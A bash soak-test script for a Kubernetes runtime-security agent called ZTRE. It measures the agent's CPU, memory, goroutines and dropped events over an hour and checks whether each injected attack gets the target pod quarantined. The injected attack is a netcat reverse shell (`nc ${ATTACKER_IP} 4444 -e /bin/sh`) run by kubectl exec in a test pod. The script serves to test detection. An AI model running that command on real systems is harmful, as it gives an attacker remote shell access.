#!/usr/bin/env bash
# ==============================================================================
# ZTRE Soak Test: Endurance Run (default 1 hour)
#
# Validates M5 stability (CPU/RAM/goroutines/drops) under a continuous legitimate
# workload, with a reverse-shell attack injected periodically on a fresh pod.
#
# Metrics are scraped directly from the agent's /metrics endpoint through
# `kubectl port-forward` (no Prometheus needed). CPU is derived from the delta of
# process_cpu_seconds_total; memory is process_resident_memory_bytes.
#
# Every attack is recorded in attacks.jsonl with its target pod, exec exit code,
# time-to-label and the agent log lines for that pod, so a missed containment can
# be diagnosed instead of only counted.
#
# Usage: soak_test.sh [duration_seconds] [attack_interval_seconds]
#        (defaults: 3600 and 300)
# Output: evidence/soak/<timestamp>/{metrics.csv,attacks.jsonl,agent-*.log,summary.json}
# ==============================================================================
set -uo pipefail

DURATION=${1:-3600}
ATTACK_INTERVAL=${2:-300}
SAMPLE_INTERVAL=${SAMPLE_INTERVAL:-60}
LABEL_WAIT=30                 # seconds to wait for the quarantine label
NS=ztre-test
AGENT_NS=ztre-system
TARGET_DEPLOY=vulnerable-app
TARGET_SELECTOR="app=vulnerable-app"
ATTACKER_IP=${ATTACKER_IP:-10.91.128.10}
PF_PORT=${PF_PORT:-19090}

RUN_ID=$(date +%Y%m%d-%H%M%S)
OUTPUT_DIR="evidence/soak/${RUN_ID}"
METRICS_CSV="$OUTPUT_DIR/metrics.csv"
ATTACKS_JSONL="$OUTPUT_DIR/attacks.jsonl"
mkdir -p "$OUTPUT_DIR"
: > "$ATTACKS_JSONL"

C_G="\033[0;32m"; C_B="\033[0;34m"; C_Y="\033[0;33m"; C_R="\033[0;31m"; C_0="\033[0m"
log_info() { echo -e "${C_B}[INFO]${C_0} $(date -Iseconds) $*"; }
log_warn() { echo -e "${C_Y}[WARN]${C_0} $(date -Iseconds) $*"; }
log_pass() { echo -e "${C_G}[PASS]${C_0} $(date -Iseconds) $*"; }
log_fail() { echo -e "${C_R}[FAIL]${C_0} $(date -Iseconds) $*"; }
now_ms()   { date +%s%3N; }

echo "======================================================================"
echo "    ZTRE Soak Test ${RUN_ID}: ${DURATION}s, attack every ${ATTACK_INTERVAL}s"
echo "======================================================================"

# --- Agent and metrics source ------------------------------------------------
AGENT_POD=$(kubectl get pods -n "$AGENT_NS" -l app.kubernetes.io/name=ztre-agent \
  --field-selector=status.phase=Running -o jsonpath='{.items[0].metadata.name}')
AGENT_IMAGE=$(kubectl get pod -n "$AGENT_NS" "$AGENT_POD" -o jsonpath='{.spec.containers[0].image}')
AGENT_RESTARTS_START=$(kubectl get pod -n "$AGENT_NS" "$AGENT_POD" -o jsonpath='{.status.containerStatuses[0].restartCount}')
log_info "Agent pod: $AGENT_POD ($AGENT_IMAGE, restarts=$AGENT_RESTARTS_START)"

PF_PID=""
start_pf() {
    [ -n "$PF_PID" ] && kill "$PF_PID" 2>/dev/null
    kubectl port-forward -n "$AGENT_NS" "pod/$AGENT_POD" "${PF_PORT}:9090" --address 127.0.0.1 \
        >"$OUTPUT_DIR/port-forward.log" 2>&1 &
    PF_PID=$!
    sleep 3
}
cleanup() {
    [ -n "$PF_PID" ] && kill "$PF_PID" 2>/dev/null
    kubectl delete pod legit-soak -n "$NS" --ignore-not-found=true --now >/dev/null 2>&1
}
trap cleanup EXIT

# scrape prints "cpu_seconds rss_bytes goroutines ingested dropped containments api_errors alerts"
scrape() {
    local body
    body=$(curl -sf --max-time 5 "http://127.0.0.1:${PF_PORT}/metrics") || {
        start_pf
        body=$(curl -sf --max-time 5 "http://127.0.0.1:${PF_PORT}/metrics") || return 1
    }
    echo "$body" | awk '
        /^#/ {next}
        { name=$1; sub(/\{.*/, "", name); v[name]+=$NF }
        END { printf "%.6f %.0f %.0f %.0f %.0f %.0f %.0f %.0f\n",
              v["process_cpu_seconds_total"]+0, v["process_resident_memory_bytes"]+0,
              v["go_goroutines"]+0, v["ztre_events_ingested_total"]+0,
              v["ztre_events_dropped_total"]+0, v["ztre_containment_actions_total"]+0,
              v["ztre_api_errors_total"]+0, v["ztre_decision_alerts_dispatched_total"]+0 }'
}

start_pf
if ! scrape >/dev/null; then
    log_fail "Agent /metrics not reachable through port-forward on 127.0.0.1:${PF_PORT}"
    exit 1
fi
log_pass "Agent metrics source ready"

# --- Workloads -----------------------------------------------------------------
kubectl apply -f deploy/workloads/ >/dev/null 2>&1 || true
# Remove pods left quarantined by earlier runs so every attack hits a fresh pod.
kubectl delete pod -n "$NS" -l ztre/quarantine=true --wait=false >/dev/null 2>&1 || true
kubectl rollout status "deployment/$TARGET_DEPLOY" -n "$NS" --timeout=120s >/dev/null 2>&1 || true

log_info "Starting continuous legitimate workload generator (legit-soak)..."
kubectl delete pod legit-soak -n "$NS" --ignore-not-found=true --now >/dev/null 2>&1 || true
kubectl run legit-soak -n "$NS" --image=alpine --restart=Always -- \
    /bin/sh -c 'while true; do ls /tmp >/dev/null 2>&1; sleep 1; done' >/dev/null 2>&1
kubectl wait --for=condition=Ready pod/legit-soak -n "$NS" --timeout=90s >/dev/null 2>&1 || true

# fresh_target prints the newest Running, non-terminating, non-quarantined target pod.
fresh_target() {
    kubectl get pods -n "$NS" -l "$TARGET_SELECTOR" -o json | python3 -c '
import json, sys
pods = [p for p in json.load(sys.stdin)["items"]
        if p["status"].get("phase") == "Running"
        and not p["metadata"].get("deletionTimestamp")
        and p["metadata"].get("labels", {}).get("ztre/quarantine") != "true"
        and all(c.get("ready") for c in p["status"].get("containerStatuses", []))]
pods.sort(key=lambda p: p["metadata"]["creationTimestamp"])
print(pods[-1]["metadata"]["name"] if pods else "")'
}

wait_fresh_target() {
    local pod="" i
    for i in $(seq 1 60); do
        pod=$(fresh_target)
        [ -n "$pod" ] && { echo "$pod"; return 0; }
        sleep 2
    done
    return 1
}

echo "timestamp,elapsed_s,cpu_millicores,memory_mib,goroutines,events_ingested,events_dropped,containments,api_errors,alerts" > "$METRICS_CSV"

read -r PREV_CPU _ < <(scrape)
PREV_T=$(now_ms)
START_S=$(date +%s)
LAST_ATTACK=0
ATTACKS=0
MISSED=0
log_info "Beginning soak (duration=${DURATION}s, sample=${SAMPLE_INTERVAL}s, attack=${ATTACK_INTERVAL}s)"

run_attack() {
    local target exec_rc t_exec t_label label="" waited=0 agent_lines verdict phase restarts
    ATTACKS=$((ATTACKS + 1))
    if ! target=$(wait_fresh_target); then
        log_fail "Attack #${ATTACKS}: no fresh Running target pod available"
        echo "{\"attack\":${ATTACKS},\"verdict\":\"NO_TARGET\"}" >> "$ATTACKS_JSONL"
        MISSED=$((MISSED + 1)); return
    fi
    log_warn "Attack #${ATTACKS}: reverse shell on ${target}"

    t_exec=$(now_ms)
    kubectl exec -n "$NS" "$target" -- /bin/sh -c "nc ${ATTACKER_IP} 4444 -e /bin/sh" >/dev/null 2>&1
    exec_rc=$?

    while [ "$waited" -lt "$LABEL_WAIT" ]; do
        label=$(kubectl get pod "$target" -n "$NS" -o jsonpath='{.metadata.labels.ztre/quarantine}' 2>/dev/null)
        [ "$label" = "true" ] && break
        sleep 1; waited=$((waited + 1))
    done
    t_label=$(now_ms)

    kubectl logs -n "$AGENT_NS" "$AGENT_POD" --since=90s 2>/dev/null \
        | grep -F "$target" > "$OUTPUT_DIR/agent-attack-${ATTACKS}.log"
    agent_lines=$(wc -l < "$OUTPUT_DIR/agent-attack-${ATTACKS}.log")

    if [ "$label" = "true" ]; then
        verdict="CONTAINED"
        log_pass "Attack #${ATTACKS} contained (label seen after ~$((t_label - t_exec)) ms, exec rc=${exec_rc})"
    else
        verdict="MISSED"; MISSED=$((MISSED + 1))
        log_fail "Attack #${ATTACKS} NOT contained within ${LABEL_WAIT}s (exec rc=${exec_rc}, agent lines=${agent_lines})"
    fi

    phase=$(kubectl get pod "$target" -n "$NS" -o jsonpath='{.status.phase}' 2>/dev/null)
    restarts=$(kubectl get pod "$target" -n "$NS" -o jsonpath='{.status.containerStatuses[0].restartCount}' 2>/dev/null)
    echo "{\"attack\":${ATTACKS},\"pod\":\"${target}\",\"exec_rc\":${exec_rc},\"verdict\":\"${verdict}\",\"label_observed_ms\":$((t_label - t_exec)),\"phase\":\"${phase}\",\"restarts\":\"${restarts}\",\"agent_log_lines\":${agent_lines}}" >> "$ATTACKS_JSONL"

    # Retire the attacked pod so the next attack hits a fresh one.
    kubectl delete pod "$target" -n "$NS" --wait=false >/dev/null 2>&1 || true
}

while true; do
    ELAPSED=$(( $(date +%s) - START_S ))
    [ "$ELAPSED" -ge "$DURATION" ] && break

    if read -r CPU_S RSS GOR ING DROP CONT APIE ALERTS < <(scrape); then
        T=$(now_ms)
        CPU_M=$(awk -v a="$CPU_S" -v b="$PREV_CPU" -v t1="$T" -v t0="$PREV_T" \
            'BEGIN { dt=(t1-t0)/1000; printf "%.1f", (dt>0 ? (a-b)/dt*1000 : 0) }')
        MEM_MI=$(awk -v r="$RSS" 'BEGIN { printf "%.1f", r/1048576 }')
        PREV_CPU=$CPU_S; PREV_T=$T
        echo "$(date -Iseconds),${ELAPSED},${CPU_M},${MEM_MI},${GOR},${ING},${DROP},${CONT},${APIE},${ALERTS}" >> "$METRICS_CSV"
        log_info "[${ELAPSED}/${DURATION}s] CPU=${CPU_M}m MEM=${MEM_MI}Mi goroutines=${GOR} ingested=${ING} dropped=${DROP} containments=${CONT}"
    else
        log_warn "metrics scrape failed at ${ELAPSED}s"
    fi

    if [ $((ELAPSED - LAST_ATTACK)) -ge "$ATTACK_INTERVAL" ] && [ "$ELAPSED" -gt 0 ]; then
        run_attack
        LAST_ATTACK=$ELAPSED
    fi

    sleep "$SAMPLE_INTERVAL"
done

# --- Analysis ------------------------------------------------------------------
AGENT_RESTARTS_END=$(kubectl get pod -n "$AGENT_NS" "$AGENT_POD" -o jsonpath='{.status.containerStatuses[0].restartCount}' 2>/dev/null)
python3 - "$METRICS_CSV" "$ATTACKS_JSONL" "$OUTPUT_DIR/summary.json" <<EOF
import csv, json, sys
rows = list(csv.DictReader(open(sys.argv[1])))
attacks = [json.loads(l) for l in open(sys.argv[2]) if l.strip()]
cpu = [float(r["cpu_millicores"]) for r in rows[1:]] or [0.0]   # first sample spans setup time
mem = [float(r["memory_mib"]) for r in rows] or [0.0]
first, last = rows[0], rows[-1]
summary = {
    "run_id": "${RUN_ID}",
    "agent_pod": "${AGENT_POD}",
    "agent_image": "${AGENT_IMAGE}",
    "git_commit": "$(git rev-parse --short HEAD 2>/dev/null)",
    "duration_s": ${DURATION},
    "samples": len(rows),
    "cpu_millicores": {"avg": round(sum(cpu) / len(cpu), 1), "peak": max(cpu)},
    "memory_mib": {"start": mem[0], "end": mem[-1], "avg": round(sum(mem) / len(mem), 1), "peak": max(mem)},
    "goroutines": {"start": int(first["goroutines"]), "end": int(last["goroutines"])},
    "events_ingested_during_run": int(float(last["events_ingested"]) - float(first["events_ingested"])),
    "events_dropped_during_run": int(float(last["events_dropped"]) - float(first["events_dropped"])),
    "api_errors_during_run": int(float(last["api_errors"]) - float(first["api_errors"])),
    "attacks": {"injected": len(attacks),
                "contained": sum(a.get("verdict") == "CONTAINED" for a in attacks),
                "missed": sum(a.get("verdict") != "CONTAINED" for a in attacks)},
    "agent_restarts": {"start": int("${AGENT_RESTARTS_START}" or 0), "end": int("${AGENT_RESTARTS_END:-0}" or 0)},
}
json.dump(summary, open(sys.argv[3], "w"), indent=2)
print(json.dumps(summary, indent=2))
EOF

echo ""
echo "Evidence: ${OUTPUT_DIR}"
if [ "$MISSED" -eq 0 ]; then
    log_pass "All ${ATTACKS} attacks contained"
else
    log_fail "${MISSED}/${ATTACKS} attacks not contained"
fi
